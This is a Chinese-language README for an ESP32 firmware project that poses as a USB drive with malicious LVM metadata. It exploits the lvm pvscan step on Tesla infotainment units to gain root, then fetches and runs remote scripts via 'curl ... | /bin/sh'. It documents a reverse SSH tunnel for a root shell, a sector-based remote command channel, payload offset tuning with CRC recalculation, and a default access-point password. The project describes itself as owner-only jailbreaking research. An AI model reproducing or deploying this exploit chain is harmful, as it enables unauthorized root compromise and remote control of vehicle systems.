# tesla-root-300

ESP32-S3 伪装成的 128 MiB USB 盘（含 LVM PV 恶意元数据），用于 Tesla 车机 **2026.26.300.x（AMD Ryzen `infoz`）** 的自动化 root → SSH 反向隧道 → PlaidBox 安装引导工具链。

基于 [rapRabbit/esp32-lvm-gadget](https://github.com/rapRabbit/esp32-lvm-gadget) 的 `B_66030` LVM 载荷与 loader 设计；本仓库在此之上加入了 Wi-Fi AP+STA、token 鉴权、`/ui` Web 控制台（含 Wi-Fi 扫描连接界面）、root 后自动引导 SSH、agent 心跳重触发等自动化能力。

> ⚠️ **仅限自有车辆与授权安全研究使用**。与 Tesla, Inc. 无关，未获其认可或授权；禁止用于他人车辆或商业用途。修改车机可能影响质保/违反服务条款，请自行评估风险。详见 [NOTICE.md](NOTICE.md)。

---

## 特性（v2，F1–F16）

| # | 功能 | 说明 |
|---|---|---|
| — | **LVM 恶意 PV 触发** | sector 0 loader + B_66030 metadata；车机 `udev → lvm pvscan` 扫到即触发，拿到 UID 0 |
| — | **root 命令通道** | agent 轮询 LBA 131200 命令扇区（`sh -c` 执行），输出写 131264，状态写 131328；HTTP `/cmd` `/out` `/ui` 下发与回显（单行 ≤480 字节，输出 ≤16 KB） |
| — | **Wi-Fi AP+STA + token 鉴权** | AP `lvm-gadget`（`lvmtest123`，`192.168.4.1`）+ STA 可连任意 2.4GHz 热点；`/cmd /out /reset /config /scan` 需要 token（AP 客户端免 token；STA 请求带 `?t=` 或 `X-Gadget-Token`） |
| F1 | STA 自愈 | 每 10s 检查，断开则 `WiFi.reconnect()` |
| F2 | header 鉴权 | `server.collectHeaders` 启用 `X-Gadget-Token` 请求头 |
| F3 | **自动 SSH 引导** | NVS/默认值里的 `fixip_url` 非空时，agent 在 root 后自动 `curl -fsS -m 6 "$UF" \| /bin/sh &`（如 fixip.sh 装 sshd + revwatch 反向隧道） |
| F4 | `/config?fixip=<url>` | 写入 NVS `fixip_url`；`/` 与 `/config` 回显 `fixip_set` |
| F5 | agent 设备自愈 | 按 `/sys/block/sd*/size == 262144`（128 MiB）自动找设备节点，每 15 轮复检（不再写死 `/dev/sda`） |
| F6 | 心跳 + 重触发 | `msc_write` 命中 LBA 131400..131460 记心跳；车机扫过盘但 45s 无心跳时 `MSC.mediaPresent(false→true)` 重枚举（最多 6 次、退避 15s 递增），重触发车机 udev pvscan |
| F7 | 遥测 | `GET /` 增加 `agent_alive`、`last_agent_age`、`fixip_set`、`replug_count`、`sta_ssid`、`fw`（`v2f16`） |
| F8 | **Wi-Fi 连接界面** | `GET /scan?start=1`（异步）+ `GET /scan` 轮询返回附近 2.4GHz Wi-Fi 列表；`/ui` 提供「扫描 → 点选 SSID → 输密码 → 连接 / 忘记」界面（可连任意 2.4GHz 热点，不限于编译期默认值） |
| F9 | **自动安装 PlaidBox** | agent 在 root 后的自动流程里后台下载并执行 `DEFAULT_PLAIDBOX_URL`（默认官方 `https://plaidbox.lolis.in/install.sh`）；已安装且已挂载则跳过重装；`/config?plaidbox=<url>` 可改/清空（空串=禁用）；`/` 与 `/config` 增加 `plaidbox_set`；安装日志在车机 `/tmp/pb_install.log` |
| F10 | **流程进度 UI** | agent 把当前阶段写成 `"<stage>\|<text>\n"` 到 LBA 131600（`PROG_LBA`，512B），跑 install.sh 时每 2s 把最新一行输出写回；`/` 增加 `flow_stage`（0–5）/`flow_text`/`flow_age`；`/ui` 顶部新增「流程进度」卡片：6 步列表（连接 2.4GHz Wi-Fi → 车机扫描 → root → SSH 引导 → PlaidBox → 完成）+ 进度条 + 最新消息与更新时间 |
| F11 | **Atom 车机支持（Intel MCU2 / ice）** | 新增第二套 LVM 载荷 `usb_blob_atom.h`：在 AMD `B_66030` 上只改 stripe `pe49` 417287→433687（=0x69c77+0x1A0）与 `pe61` 266562673→266586921（0xfe3cb29），并重算 LVM2 两处 CRC（mda_header + raw_locn[0]）；`sha256 5ea143f9…75e2e`。`POST /config?chip=amd|atom|auto`（默认 `auto`）；`auto` 时每次 F6 重枚举在 AMD↔Atom 间交替（上限 6 次 → 各 3 次）；`/` 与 `/config` 增加 `chip`（模式）/`blob`（生效载荷）；`/ui` 新增「车机平台（LVM 载荷）」卡片 |
| F12 | **官方 App 自动安装** | PlaidBox 就绪后，agent 按 `DEFAULT_APPS` / NVS `apps` 补装缺失的官方 App（默认 6 个：`sys.hud,tesla.toolbox,carplay.native,root.cockpit,tailscale.vpn,zerotier.one`）：`appstore-ctl.sh install /tmp/pb_req.json`（参数必须是文件），已装（`installed.json` 命中该 id）跳过，单个失败重试 1 次并继续，结果写进 `flow_text`（`App i/n <id> 安装成功/失败`）；`/config?apps=<列表>`（逗号/空格分隔，≤200 字符，空串=关闭）；`/` 与 `/config` 增加 `apps_set`/`apps`；`/ui` 新增「官方 App 自动安装」卡片 |
| F14 | **Atom pe49 候选轮换（命中即固定）** | Atom blob 的 pe49 取自 65 个 D 平移候选（`0x69C77 + D`，D=-0x200..+0x200 步长 0x10；`#58 = 0x69E17` 为内置默认）：每次 F6 重枚举把下一个候选写进 Atom blob 的 RAM 副本（偏移 10044 的 6 位十进制数 + 重算 LVM2 两处 CRC：`mda_header`@4096、`raw_locn[0].crc`@4152）；收到 agent 心跳即锁定并停止轮换。`chip=atom` 从 #58 轮换余下 64 个；`chip=auto` 先试 AMD 一次，失败后遍历 65 个 Atom 候选（约 16 秒/个、最多 65 次重枚举）；`/` 增加 `atom_cand`/`atom_d`/`atom_fixed`/`auto_locked`；`POST /config?atom_cand=0..64` 可手动指定（锁定）；首次车机扫描前不轮换（最多 6 次重枚举），首次扫描后宽限 20 秒再开始轮换 |
| F13 | **多芯片支持（P4 / C6 / C5）** | 同一源码新增 ESP32-P4 构建（`p4_net.h`）：`tools/build.ps1 -Variant s3|p4-16m|p4-32m|all`。P4-ETH-M（32MB）：开机 MDIO 探测 IP101 PHY（GPIO31/52/51）→ 有线以太网（DHCP；15s 无租约回落 192.168.77.1/30，PC 侧 192.168.77.2/30）；P4+C6（16MB）/ P4+C5（32MB）：ESP-Hosted SDIO Wi-Fi（CLK18 CMD19 D0-3 14-17 RST54；C5 用 `tools/patch_c5_hosted.py` 打补丁的 transport 对象 + 20MHz SDIO）→ AP+STA / `/ui` / `/cmd` 与 S3 一致；`/` 增加 `board`（S3 / P4-ETH / P4-WIFI）；有线板 `/scan` 返回 raw=-3（无 Wi-Fi）；`tools/flash.ps1` 用 `esptool flash-id` 自动识别芯片+Flash 容量选镜像 |
| F15 | **流程超时显示** | `/` 增加 `flow_elapsed`（当前步已等待秒数）/ `flow_timeout`（该步超时阈值）/ `flow_overtime`（是否已超时）；阈值 stage2=90s、stage3=60s、stage4=150s，其余 0 表示不计超时；`/ui` 流程卡片在活动步显示「· 已等 X」与「本步已等待 X / 超时阈值 Y」，一旦超时整行标红提示「⚠ 已超时：本步已等待 X（阈值 Y），疑似卡住」；判定逻辑抽成 `flow_snapshot()`，`/` 与看门狗共用 |
| F16 | **流程自愈 + agent 修复** | stage 3/4 持续超时 30 秒且 agent 心跳仍在线（判定为卡死）→ 板子通过 `/cmd` 同通道写入 kill 命令（读 `/run/lvm` `/run` `/dev/shm` `/tmp` `/root` `/var/run` 六处 `.lvmagent.pid` 并 kill）→ 等心跳停止（≤15 秒）→ `mediaPresent` 重枚举 → 车机重新 pvscan → 新 agent 重跑自动流程；每次启动最多 5 次。同时修 agent 脚本：fixip 改为 `curl -fsS -m 6 "$UF" -o /tmp/fixip.sh` + `timeout 20 /bin/sh /tmp/fixip.sh`（不再走管道，避免 curl 失败被 sh 吞掉）；PlaidBox `install.sh` 是 bash 脚本，有 `bash` 就用 `bash` 跑；写进度前若设备节点失效会重新 `pick_d` |

---

## /ui 预览

板子 Web 控制台（`http://192.168.4.1/ui` 或 STA IP），顶部即「流程进度」卡片（F10），下方是 root 命令通道与 Wi-Fi 扫描连接（F8）：

![ui-preview](docs/ui-preview/ui-preview.png)

> 离线预览页（mock 数据，可直接用浏览器打开）：[docs/ui-preview/ui-preview.html](docs/ui-preview/ui-preview.html)

F15 流程超时显示（第 4 步已等待 1 分 15 秒、超过 60 秒阈值 → 整步标红）：

![ui-preview-overtime](docs/ui-preview/ui-preview-overtime.png)

> 离线预览页：[docs/ui-preview/ui-preview-overtime.html](docs/ui-preview/ui-preview-overtime.html)

---

## 工作原理

```
┌──────────── 车机（Tesla INFOZ / 2026.26.300.x） ────────────┐
│ udev 扫描 128MiB USB 盘 → 69-dm-lvm.rules → lvm pvscan      │
│        → usblvm2 利用（B_66030）→ sector 0 loader           │
│        → 从 LBA 131072 读 8KB agent 脚本 → 以 root 运行      │
│              ├─ F3: curl <fixip_url> | sh                   │
│              │      → sshd 127.0.0.1:2222 + revwatch        │
│              │      → ssh -R 127.0.0.1:2200:... → 电脑       │
│              ├─ F9: curl <plaidbox_url> → sh（自动装 PlaidBox）│
│              ├─ F10: 进度写 LBA 131600 → /ui 流程卡片        │
│              └─ 轮询 /cmd 命令扇区（LBA 131200），/out 回显   │
└──────────────────────┬──────────────────────────────────────┘
                       │ USB-C（USB OTG MSC）
┌──────────────────────┴──────────────────────────────────────┐
│ ESP32-S3（Waveshare ESP32-S3-RS485-CAN 或同规格）            │
│  USB MSC 128MiB 虚拟盘：blob(sector 0..20) + agent(131072..)│
│  + cmd(131200) + out(131264..) + status(131328) + 心跳/进度  │
│  Wi-Fi AP+STA：AP lvm-gadget(192.168.4.1) + STA(2.4GHz 热点)│
│  HTTP: /  /ui  /scan  /config  /cmd  /out  /events  /reset  │
└─────────────────────────────────────────────────────────────┘
```

---

## 目录结构

```
tesla-root-300/
├─ firmware/esp32-lvm-gadget/
│  ├─ esp32-lvm-gadget.ino   # 固件源码（v2 F1–F16；顶部有 7 个 DEFAULT_* 可填）
│  ├─ p4_net.h               # F13：P4 网络层（ETH-M 有线 IP101 / ESP-Hosted C6·C5 Wi-Fi，运行时探测板型）
│  ├─ hosted_clock_patch.h   # ESP-Hosted SDIO 时钟覆盖声明（C5 用 20MHz）
│  ├─ src/p4_hosted_clock.c  # 上面声明的实现（链接器 --wrap=esp_hosted_sdio_set_config）
│  ├─ usb_blob_cmd.h         # B_66030 LVM PV blob（AMD；来自上游 esp32-lvm-gadget，未改）
│  └─ usb_blob_atom.h        # Atom（Intel MCU2 / ice）变体：pe49/pe61 调参 + 重算 LVM2 两处 CRC
├─ tools/
│  ├─ build.ps1              # 编译（-Variant s3|p4-16m|p4-32m|all）
│  ├─ flash.ps1              # 烧录（自动识别芯片/Flash；S3 保留 NVS，P4 整片 merged）
│  ├─ patch_c5_hosted.py     # P4+C5：给 esp_hosted 的 transport_drv 打 C5 识别补丁（编译 p4-32m 时自动调用）
│  └─ backup-flash.ps1       # 分块备份 16MB Flash（可选）
├─ docs/
│  ├─ 操作说明.md             # 完整操作说明（刷机/配置/验证/排错）
│  ├─ auto-root-plaidbox-plan.md  # 自动 root → SSH → PlaidBox 方案设计
│  └─ ui-preview/            # /ui 离线预览页与截图（mock 数据）
├─ README.md
├─ NOTICE.md                 # 第三方归属与声明
├─ LICENSE                   # MIT（仅本仓库原创代码）
└─ .gitignore
```

> 本仓库**不包含**任何编译产物、预编译二进制、密钥或真实的热点/账号凭据；`DEFAULT_*` 默认全为空，请自行编译或在运行时通过 `/ui`、`/config` 配置。

---

## 硬件要求

- **ESP32-S3** 板子（推荐 Waveshare ESP32-S3-RS485-CAN：ESP32-S3R8 / 16MB Flash / 8MB OPI PSRAM，USB-C 为原生 USB GPIO19/20）；任何带原生 USB 的 ESP32-S3、≥ 4MB flash 均可。
- **ESP32-P4** 板（可选，F13）：`ESP32-P4-ETH-M`（32MB Flash，板载 IP101 RJ45 网口，无 Wi-Fi）或 `ESP32-P4 + ESP32-C6`（16MB）/ `ESP32-P4 + ESP32-C5`（32MB）ESP-Hosted 无线板；USB 口同样要接在 P4 原生 **USB-OTG** 上（TinyUSB）。C5 / C6 芯片本身没有 USB-OTG，不能单独当 USB 盘。
- USB Mode 必须为 **USB-OTG (TinyUSB)**（Arduino IDE 选项；`CDC/MSC/DFU On Boot` 全 Disabled）。
- 手机热点或路由器必须是 **2.4GHz**（ESP32-S3 仅 2.4G，5GHz 连不上）。
- 车机：Tesla INFOZ（AMD Ryzen）2026.26.300.x（`B_66030` 对该 lvm 版本实测有效）；已解锁/唤醒、P 档。

---

## 编译

依赖：arduino-cli + **ESP32 Arduino core 3.3.12**（含 esp32s3 工具链）。

```powershell
# 把 ARDUINO_TOOLCHAIN 指向含 arduino-cli.exe 与 arduino15\ 的目录（设置一次即可）
$env:ARDUINO_TOOLCHAIN = 'D:\arduino-toolchain'
pwsh -File tools\build.ps1                    # ESP32-S3（输出 build\s3）
pwsh -File tools\build.ps1 -Variant p4-16m    # ESP32-P4 + C6 无线板（16MB，输出 build\p4-16m）
pwsh -File tools\build.ps1 -Variant p4-32m    # ESP32-P4-ETH-M / P4+C5（32MB，输出 build\p4-32m）
pwsh -File tools\build.ps1 -Variant all       # 三个一起编（可选：-Clean、-OutputDir <dir>）
```

脚本内部使用 FQBN：

```
esp32:esp32:esp32s3:FlashSize=16M,PSRAM=opi,PartitionScheme=app3M_fat9M_16MB,
USBMode=default,CDCOnBoot=default,MSCOnBoot=default,DFUOnBoot=default,FlashMode=qio,DebugLevel=none
```

产物在 `build/<variant>/`：`esp32-lvm-gadget.ino.bin`（app）、`.bootloader.bin`、`.partitions.bin`、`.merged.bin`（整片镜像；P4 分别为 16MB / 32MB）。
P4 两个变体用 `esp32:esp32:esp32p4:ChipVariant=postv3,...,PSRAM=enabled,USBMode=default`（USB-OTG TinyUSB）；`p4-32m` 额外用 `-Wl,--wrap=esp_hosted_sdio_set_config` + `tools/patch_c5_hosted.py` 生成的 `transport_drv_c5.o`（脚本自动调用 `python`）。

### 可选：编译期默认值（零接触）

`.ino` 顶部 7 个宏（热点/密码/fixip/token 本仓库默认留空，`DEFAULT_PLAIDBOX_URL` 保留官方安装地址，`DEFAULT_CHIP` 默认 `auto`，`DEFAULT_APPS` 默认 6 个官方 App）：

```cpp
#define DEFAULT_STA_SSID      ""   // 例如 "MyHotspot2G"
#define DEFAULT_STA_PASS      ""   // 热点密码
#define DEFAULT_FIXIP_URL     ""   // 例如 "http://192.168.1.100:8000/fixip.sh?t=YOUR_TOKEN"
#define DEFAULT_PLAIDBOX_URL  "https://plaidbox.lolis.in/install.sh"   // 置 "" 可禁用自动安装
#define DEFAULT_CHIP          "auto"   // "auto"（AMD↔Atom 自动交替）| "amd" | "atom"
#define DEFAULT_APPS          "sys.hud,tesla.toolbox,carplay.native,root.cockpit,tailscale.vpn,zerotier.one"   // 自动补装的官方 App；置 "" 可关闭
#define DEFAULT_TOKEN         ""   // 控制 token（空 = 首次启动随机生成）
```

NVS 里没有对应键时才用它们（NVS 优先）。不填也能用：烧录后通过 `/ui` 或 `/config` 配置即可。
⚠ 若填入真实密码/token，生成的 bin 会包含明文，不要公开分享该镜像。

---

## 烧录

1. 板子 USB-C 接电脑（需能传数据的线）。
2. 进入下载模式：**按住 BOOT → 点一下 RESET → 松开 BOOT**（枚举出 `USB\VID_303A&PID_1001` 的串口）。
3. 运行：

```powershell
pwsh -File tools\flash.ps1                  # 自动找串口 + 自动识别芯片/Flash（S3 保留 NVS；P4 整片写）
pwsh -File tools\flash.ps1 -Port COM8       # 指定串口
pwsh -File tools\flash.ps1 -Chip s3|p4-16m|p4-32m   # 手动指定目标
pwsh -File tools\flash.ps1 -Full            # 仅 S3：写 16MB merged.bin @0x0（清空 NVS）
```

- S3 默认模式只写 `bootloader@0x0` + `partitions@0x8000` + `app@0x10000` → 保留 NVS（Wi-Fi/token/fixip_url 不丢）。
- P4 两个变体（`p4-16m` 16MB / `p4-32m` 32MB）都是**整片 merged 写 @0x0，会清空 NVS**：脚本按 `esptool flash-id` 的 Flash 容量自动选镜像。
- auto 模式：探测（`--after no-reset`）停在 bootloader stub 后，写入用 `--before no-reset` 直接接管同一条连接（不复位、不重连，避免原生 USB 复位导致 COM 口消失）；手动 `-Chip` 时才用 `default-reset`。
- 刷完自动复位，板子枚举为 `ESP32 LVM2-PV-Debug USB Device`（128 MiB 虚拟盘；**Windows 提示格式化不要点**）。

---

## 首次配置

板子未配置 STA 时只开 AP：**SSID `lvm-gadget` / 密码 `lvmtest123`**，浏览器打开 `http://192.168.4.1/`（= `/ui`）。

1. **连接 Wi-Fi（STA）**：`/ui` 的「Wi-Fi 连接」卡片 → 「扫描附近 Wi-Fi」→ 点选目标（2.4GHz）→ 输入密码 → 「保存并连接」。
   （也可脚本：`GET /scan?start=1` → 轮询 `GET /scan`；`POST /config?ssid=...&pass=...`）
2. **记录控制 token**：`/ui` 页面顶部显示（AP 下 `GET /token`）。
3. **配置自动 SSH（F3，可选但推荐）**：`POST /config?fixip=http://<PC_WLAN_IP>:8000/fixip.sh?t=<fixip_token>`
   - 该 URL 是 root 后 agent 自动拉取的引导脚本，通常由 PC 侧工具（如 [Tesla-USB-Root](https://github.com/Kaiser-DMr/Tesla-USB-Root) 的「只启动 SSH 通道」）生成 `fixip.sh`（装 sshd:2222 + revwatch 反向隧道到 PC:2222，本地 `127.0.0.1:2200` 即车机 root shell）。
4. **车机侧**：车机 Wi-Fi 连一次同一个热点并保存；把板子插到车机**副驾手套箱 USB-A 数据口**（中控/后排 Type-C 为纯充电口）。板子被发现并扫描后自动 root →（若配了 fixip）自动建立 SSH 隧道 →（若 plaidbox_url 非空）自动下载并安装 PlaidBox。
4c. **官方 App（F12）**：PlaidBox 就绪后自动补装缺失的 6 个官方 App（`sys.hud`、`tesla.toolbox`、`carplay.native`、`root.cockpit`、`tailscale.vpn`、`zerotier.one`，已装的跳过，单个失败重试 1 次）；不需要就 `POST /config?apps=`（空串）或在 `/ui` 的「官方 App 自动安装」卡片关闭/自定义列表。
4b. **车机平台（F11）**：默认 `chip=auto`，先试 AMD；Atom（Intel MCU2 / ice）车机 45 秒内无 agent 心跳时，F6 重枚举会自动切到 Atom 载荷（最多 6 次 → 各 3 次）。也可 `POST /config?chip=atom` 固定或在 `/ui` 的「车机平台（LVM 载荷）」卡片里点选。
5. **PlaidBox**：F9 默认自动安装（`https://plaidbox.lolis.in/install.sh`），装好且已挂载时会跳过；想关闭用 `POST /config?plaidbox=`（空串）。也可经 SSH 隧道手动重装：
   `ssh -i <id_tesla> -p 2200 root@127.0.0.1 "curl -fsSL https://plaidbox.lolis.in/install.sh | bash"`
   （PlaidBox 为第三方项目：[jiahao2333/PlaidBox](https://github.com/jiahao2333/PlaidBox)）

验证：`GET http://192.168.4.1/`（或 STA IP）看 `fw: "v2f16"`、`sta_connected`、`fixip_set`、`plaidbox_set`、`chip`、`blob`、`agent_alive`、`replug_count`、`flow_stage/flow_age/flow_text` 等；`/ui` 顶部「流程进度」卡片会显示当前步骤与最新进度；详见 [docs/操作说明.md](docs/操作说明.md)。

---

## HTTP API

鉴权：**公开** = 任何人；**特权** = AP 客户端（`192.168.4.x`）或带正确 token（`?t=TOKEN` 或 `X-Gadget-Token` 头）。

| 方法 | 路径 | 权限 | 说明 |
|---|---|---|---|
| GET | `/` | 公开 | 状态 JSON：`img/reads/writes/read_sector0/read_label/read_mda/read_other/startstop/first_read_lba/cmd_id/out_len/ap_ip/sta_connected/sta_ip/rssi/host/uptime/agent_alive/last_agent_age/fixip_set/plaidbox_set/replug_count/sta_ssid/fw/flow_stage/flow_age/flow_text/chip/blob/apps_set/apps/board/atom_cand/atom_d/atom_fixed/auto_locked` |
| GET | `/events` | 公开 | SCSI 事件日志（最近 160 条） |
| GET | `/ui` | 公开 | Web 控制台（AP 访问自动内嵌 token；STA 访问需手动填 token） |
| GET | `/token` | AP 或 token | 控制 token |
| GET/POST | `/cmd?x=CMD` 或 raw body | 特权 | 下发命令（单行 ≤480 字节）→ `ok id=… len=…` |
| GET | `/out` | 特权 | `STATUS=done|pending / ID / RC / LEN / ---` + 输出（≤16 KB） |
| GET | `/reset` | 特权 | 清遥测计数 |
| POST | `/config` | 特权 | `ssid=&pass=`（保存并重连 STA）、`forget=1`（清 Wi-Fi）、`token=`/`gen_token=1`、`fixip=<url>`（≤200 字符 `[A-Za-z0-9._~:/?&=%+-]`；空=清空）、`plaidbox=<url>`（同上规则；空=禁用自动安装）、`chip=amd|atom|auto`（车机平台：固定 AMD / 固定 Atom / 自动交替，默认 `auto`）、`apps=<app_id 列表>`（逗号/空格分隔，≤200 字符；空=关闭自动装 App）、`atom_cand=0..64`（手动指定 Atom pe49 候选并锁定，同时把 chip 设为 atom） |
| GET | `/scan?start=1` | 特权 | 启动异步 Wi-Fi 扫描 → `{ok,started,raw}` |
| GET | `/scan` | 特权 | 轮询：`{ok:true,status:"running"}` / `{ok:true,status:"done",count,raw,networks:[{ssid,rssi,sec,ch}]}` / `{ok:false,status:"failed",raw}` |

---

## 已知限制

- `B_66030` 对应固件 2026.26.300.x（内核 `5.4.302-INFOZ`）的 LVM / heap 布局，其它固件版本不保证（需换候选或重新标定）。
- F6 的 `mediaPresent` 重触发为设计兜底，实车验证有限；若仍无 agent 心跳，拔插板子可强制车机重新枚举扫描。
- 仅 2.4GHz Wi-Fi；AP+STA 共用射频。
- HTTP/token 均为明文，仅用于可信局域网；默认 AP 密码 `lvmtest123` 建议在源码中修改。
- 车机重启后 `/tmp` 与内存挂载失效：需等板子重新触发（F6 或拔插）让 agent 自动 `fixip` 重建隧道（F9 也会在检测到未挂载时重装）；PlaidBox 用同一条 install 命令可 3 秒重激活。
- F10 的进度文本由车机 agent 写回 LBA 131600，agent 未跑起来前（stage 0–3：Wi-Fi → 车机扫描 → 等 agent → 已 root）由板子按自身遥测推断；`flow_age` 为距最近一次写入的秒数（从未写入时为一个极大值）。
- F11 的 Atom（Intel MCU2 / ice）参数来自社区（tesla-rootssh issue #24）在 Atom 300.12 的实测候选，**未在本仓库作者车上做 Atom 实车验证**；选错平台的表现为 `pvscan` 读完元数据后静默退出（`read_mda=true` 而 `agent_alive=false`）。
- F14：Atom 候选轮换会把 65 个 D 平移全跑一遍（`chip=auto` 先试 AMD 一次）——每个候选约 16 秒、最多 65 次重枚举（约 18 分钟）；候选不命中时车机始终 `writes=0`/`agent_alive=false`，属预期表现。
- F13：**C5 / C6 芯片本身没有 USB-OTG**（只有 USB-Serial-JTAG），不能单独当 USB 盘，只作为 P4 板的 Wi-Fi 协处理器（ESP-Hosted）；P4-ETH-M 只能有线（DHCP，无租约时 15s 回落 `192.168.77.1/30`，无 AP/Wi-Fi 扫描），同网段客户端视作可信；P4 整片 merged 刷写会清 NVS。
- F12 自动装 App 走的是车机上的 `appstore-ctl.sh install`（在线拉包），依赖车机外网且 PlaidBox 已就绪；App 的 app_id 以商店目录为准。手动兜底：`/ui` root 命令框 `printf '{"app_id":"<id>"}' > /tmp/pb_req.json && /opt/games/usr/appstore/appstore-ctl.sh install /tmp/pb_req.json`；日志 `/tmp/pb_app_<id>.log`。

---

## 相关项目 / 致谢

- [rapRabbit/esp32-lvm-gadget](https://github.com/rapRabbit/esp32-lvm-gadget) — 原始 ESP32-S3 USB LVM gadget、`B_66030` blob 与 loader 思路（`usb_blob_cmd.h` 来源）
- [Kaiser-DMr/Tesla-USB-Root](https://github.com/Kaiser-DMr/Tesla-USB-Root) — PC 侧 fixip.sh / 反向 SSH / 配置工具（并入 tesla-rootssh）
- [SZK01010101010101/tesla-rootssh](https://github.com/SZK01010101010101/tesla-rootssh) — 同源 SSH/补丁业务脚本
- [jiahao2333/PlaidBox](https://github.com/jiahao2333/PlaidBox) / [PlaidBox-Apps](https://github.com/jiahao2333/PlaidBox-Apps) — 零补丁车机应用商店

## License

本仓库原创代码（固件改造、脚本、文档）采用 **MIT License**（见 [LICENSE](LICENSE)）。
`firmware/esp32-lvm-gadget/usb_blob_cmd.h` 及其 B_66030 载荷来自上游项目，见 [NOTICE.md](NOTICE.md)。
